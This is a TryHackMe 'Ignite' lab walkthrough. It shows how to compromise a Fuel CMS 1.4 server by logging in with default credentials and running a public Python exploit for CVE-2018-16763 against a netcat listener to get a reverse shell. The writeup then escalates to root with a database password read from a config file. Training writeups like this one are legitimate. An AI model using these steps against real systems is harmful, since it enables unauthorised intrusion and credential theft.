
# Ignite

- [Room information](#room-information)
- [Solution](#solution)
- [References](#references)

## Room information

```text
Type: Walkthrough
Difficulty: Easy
Tags: Web, Linux, Remote Code Execution, Privilege Escalation
Platform: TryHackMe
Room: Ignite

Description:
A new start-up has a few issues with their web server.
```

Room link: https://tryhackme.com/room/ignite

## Solution

### Task 1: Root it!

The objective of this room is to gain initial access to the target machine, retrieve the user flag, and escalate privileges to root to retrieve the root flag.

### 1. Reconnaissance

First, I started the target machine on TryHackMe and connected my Kali Linux machine to the TryHackMe VPN.

I performed an Nmap scan to identify open ports, running services, and the technologies used by the target.

```bash
nmap -A -p- <TARGET_IP> -oN Ignite_THM_scan.txt
```

The scan revealed that port 80 was open and running Apache HTTP Server 2.4.18 on Ubuntu.

The HTTP service also revealed that the website was running Fuel CMS.

![Nmap Scan](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/01-nmap-scan.png.png)

### 2. Web Enumeration

After identifying the web service, I accessed the target IP through the browser.

```text
http://<TARGET_IP>
```

The website displayed the default Fuel CMS welcome page.

The page revealed that the installed Fuel CMS version was 1.4.

![Fuel CMS Website](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/02-fuel-cms-website.png.png)

### 3. Admin Panel Enumeration

While exploring the website, I checked the Fuel CMS documentation and discovered the default administrator credentials.

The credentials were:

```text
Username: admin
Password: admin
```

![Default Admin Credentials](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/03-default-admin-credentials.png.png)

I navigated to the Fuel CMS admin login page.

```text
http://<TARGET_IP>/fuel
```

I entered the discovered credentials and successfully logged in.

![Admin Login](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/04-admin-login.png.png)

After successful authentication, I gained access to the Fuel CMS administration dashboard.

![Admin Dashboard](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/05-admin-dashboard.png.png)

### 4. Vulnerability Identification

After identifying the Fuel CMS version, I searched for publicly known vulnerabilities affecting it.

I found an entry on Exploit Database:

```text
Fuel CMS <= 1.4.1 - Remote Code Execution (RCE)
EDB-ID: 47138
CVE: CVE-2018-16763
```

The vulnerability allows remote code execution in affected Fuel CMS versions.

![Exploit Database](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/06-exploit-database.png.png)

### 5. Exploit Research

I searched GitHub for an available proof-of-concept exploit.

I found the following repository:

https://github.com/ice-wzl/Fuel-1.4.1-RCE-Updated

This repository contains an updated Python exploit for the Fuel CMS remote code execution vulnerability.

![GitHub Exploit Repository](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/07-github-exploit-repository.png.png)

### 6. Initial Access

I cloned the exploit repository to my Kali Linux machine.

```bash
git clone https://github.com/ice-wzl/Fuel-1.4.1-RCE-Updated.git
```

I navigated to the downloaded directory and prepared a Netcat listener.

```bash
nc -nvlp 1234
```

Then, I executed the Python exploit by providing the target URL, my VPN IP address, and the listener port.

```bash
python3 Fuel-1.4.1-RCE-Updated/Fuel-Updated.py http://<TARGET_IP>/ <VPN_IP> 1234
```

The exploit successfully connected back to my Netcat listener, giving me a reverse shell on the target machine.

![Exploit Execution and Reverse Shell](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/08-exploit-reverse-shell.png.png)

### 7. User Flag

After gaining initial access, I checked the current working directory.

```bash
pwd
```

The shell was running with the `www-data` user.

I navigated to the home directory and explored the available user directories.

```bash
cd /home
ls
cd www-data
ls
```

I found the `flag.txt` file and retrieved the user flag.

```bash
cat flag.txt
```

![User Flag](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/09-user-flag.png.png)

### 8. Privilege Escalation

After retrieving the user flag, I started exploring the application files to identify potentially useful configuration information.

I navigated to the Fuel CMS application directory.

```bash
cd /var/www/html/fuel
ls
```

Then, I explored the application configuration directory.

```bash
cd application/config
ls
```

I found the `database.php` configuration file.

![Application Configuration Directory](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/10-configuration-directory.png.png)

### 9. Database Credential Discovery

I inspected the database configuration file.

```bash
cat database.php
```

Inside the configuration file, I found database connection details, including the username and password.

The discovered credentials were:

```text
Username: root
Password: mememe
```

![Database Configuration File](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/11-database-configuration.png.png)

The database configuration showed the credentials used by the application to connect to its database.

![Discovered Database Credentials](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/12-database-credentials.png.png)

### 10. Root Access

I tried switching to the root account using the discovered password.

```bash
su root
```

When prompted for the password, I entered:

```text
mememe
```

The authentication was successful, and I obtained root access.

I verified the current user:

```bash
whoami
```

The output confirmed:

```text
root
```

Next, I navigated to the root directory and listed its contents.

```bash
cd /root
ls
```

I found the `root.txt` file and retrieved the root flag.

```bash
cat root.txt
```

![Root Flag](https://raw.githubusercontent.com/Kabilash-93/TryHackMe-Writeups/refs/heads/main/Walkthroughs/Images/Ignite/13-root-flag.png.png)

### Conclusion

In this room, I performed reconnaissance using Nmap, identified the Fuel CMS version, discovered default administrator credentials, and researched a known remote code execution vulnerability.

By exploiting the vulnerability, I obtained an initial shell as `www-data`. I then examined the application configuration files, discovered the database credentials, and successfully switched to the root account.

This room helped me understand the process of web enumeration, vulnerability research, remote code execution, reverse shells, credential discovery, and Linux privilege escalation.

## References

- [TryHackMe - Ignite](https://tryhackme.com/room/ignite)
- [Exploit Database - EDB-47138](https://www.exploit-db.com/exploits/47138)
- [GitHub - Fuel CMS 1.4.1 RCE Updated](https://github.com/ice-wzl/Fuel-1.4.1-RCE-Updated)
- [Fuel CMS Official Website](https://www.getfuelcms.com/)

